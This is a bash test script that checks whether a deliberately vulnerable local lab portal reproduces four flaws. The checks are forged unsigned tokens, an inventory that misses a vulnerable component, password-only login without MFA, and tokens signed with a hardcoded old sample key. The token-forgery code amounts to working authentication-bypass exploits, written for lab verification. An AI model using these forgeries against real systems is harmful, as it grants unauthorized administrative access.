#!/usr/bin/env bash
# main（脆弱な構成）で、4つの層の問題がそれぞれ再現することを確かめる。
# 1件でも期待どおりでなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21720}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-component-portal-lab"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="'"${SERVICE_ID}"'" and d.get("users_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL}" >&2
  exit 1
fi

echo "=== [1] Component layer: forged legacy (v1) token reaches the management console ==="
python3 - "$BASE_URL" <<'PY'
import base64, json, sys, time, urllib.error, urllib.request
base = sys.argv[1]

def get(path, token):
    req = urllib.request.Request(base + path, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        return e.code, None

payload = base64.urlsafe_b64encode(json.dumps({"sub": "ops_admin", "exp": int(time.time()) + 600}).encode()).rstrip(b"=").decode()
forged = "v1." + payload
st, body = get("/api/console/zones", forged)
if st != 200 or not isinstance(body, dict) or len(body.get("zones", [])) != 4:
    sys.exit(f"FAIL: expected forged v1 token to open the console on vulnerable main (status={st})")
st_me, me = get("/api/me", forged)
if st_me != 200 or (me or {}).get("username") != "ops_admin":
    sys.exit(f"FAIL: expected forged v1 token to act as ops_admin (status={st_me})")
print(f"REPRODUCED Layer 1: an unsigned v1 token was accepted; console returned {len(body['zones'])} zones as ops_admin.")
PY
runtime_ver="$(docker compose exec -T portal python3 -c 'import lab_authkit; print(lab_authkit.__version__)')"
if [[ "$runtime_ver" != "1.4.2" ]]; then
  echo "FAIL: expected running lab_authkit 1.4.2, got '${runtime_ver}'" >&2
  exit 1
fi

echo "=== [2] Inventory layer: department inventories miss the running vulnerable component ==="
default_out="$(docker compose exec -T portal python3 -m lab_inventory.match)"
canary_id="CANARY-$(date +%s)-$$"
canary_feed="{\"advisories\":[{\"id\":\"${canary_id}\",\"component\":\"lab_authkit\",\"affected_versions\":[\"${runtime_ver}\"]}]}"
canary_out="$(docker compose exec -T portal python3 -m lab_inventory.match --feed-json "$canary_feed")"
python3 - "$default_out" "$canary_out" "$canary_id" <<'PY'
import json, sys
default = json.loads(sys.argv[1].strip().splitlines()[-1])
canary = json.loads(sys.argv[2].strip().splitlines()[-1])
cid = sys.argv[3]
names = {c.get("component") for c in default.get("inventory", [])}
if "lab_authkit" in names:
    sys.exit("FAIL: expected lab_authkit to be missing from the department inventories on vulnerable main")
if default.get("findings") != []:
    sys.exit(f"FAIL: expected 0 findings for the bundled advisory feed on vulnerable main, got {default.get('findings')}")
if "oss" in default.get("scan_types", []):
    sys.exit("FAIL: expected OSS to be out of scan scope on vulnerable main")
if any(f.get("advisory_id") == cid for f in canary.get("findings", [])):
    sys.exit("FAIL: expected the canary advisory for the running lab_authkit to be missed on vulnerable main")
print("REPRODUCED Layer 2: LAB-ADV-2026-0042 affects the running lab_authkit 1.4.2, but the matcher reported 0 findings "
      f"(inventory={sorted(names)}, scan_types={default.get('scan_types')}).")
PY

echo "=== [3] MFA layer: password-only login succeeds ==="
python3 - "$BASE_URL" <<'PY'
import json, sys, urllib.error, urllib.request
base = sys.argv[1]
req = urllib.request.Request(base + "/api/login", data=json.dumps({"username": "yamada", "password": "demo-pass-yamada"}).encode(),
                             headers={"Content-Type": "application/json"}, method="POST")
try:
    with urllib.request.urlopen(req, timeout=5) as r:
        st, body = r.status, json.loads(r.read().decode("utf-8"))
except urllib.error.HTTPError as e:
    st, body = e.code, {}
token = body.get("token") if isinstance(body, dict) else None
if st != 200 or not token:
    sys.exit(f"FAIL: expected password-only login to succeed on vulnerable main (status={st})")
req = urllib.request.Request(base + "/api/me", headers={"Authorization": "Bearer " + token})
with urllib.request.urlopen(req, timeout=5) as r:
    me = json.loads(r.read().decode("utf-8"))
if me.get("username") != "yamada":
    sys.exit("FAIL: expected /api/me to return yamada")
print("REPRODUCED Layer 3: login with ID and password only (no one-time code) returned a working session.")
PY

echo "=== [4] Credential layer: token signed with the old sample key is still accepted ==="
python3 - "$BASE_URL" <<'PY'
import base64, hashlib, hmac, json, sys, time, urllib.error, urllib.request
base = sys.argv[1]
old_key = b"lab-authkit-sample-signing-key"
now = int(time.time())
payload = base64.urlsafe_b64encode(json.dumps({"sub": "ops_admin", "iat": now, "exp": now + 600}, separators=(",", ":")).encode()).rstrip(b"=").decode()
head = "v2." + payload
token = head + "." + hmac.new(old_key, head.encode(), hashlib.sha256).hexdigest()
req = urllib.request.Request(base + "/api/console/zones", headers={"Authorization": "Bearer " + token})
try:
    with urllib.request.urlopen(req, timeout=5) as r:
        st, body = r.status, json.loads(r.read().decode("utf-8"))
except urllib.error.HTTPError as e:
    st, body = e.code, {}
if st != 200 or len(body.get("zones", [])) != 4:
    sys.exit(f"FAIL: expected a token signed with the old sample key to open the console on vulnerable main (status={st})")
print("REPRODUCED Layer 4: a v2 token signed with the old sample signing key opened the console as ops_admin.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
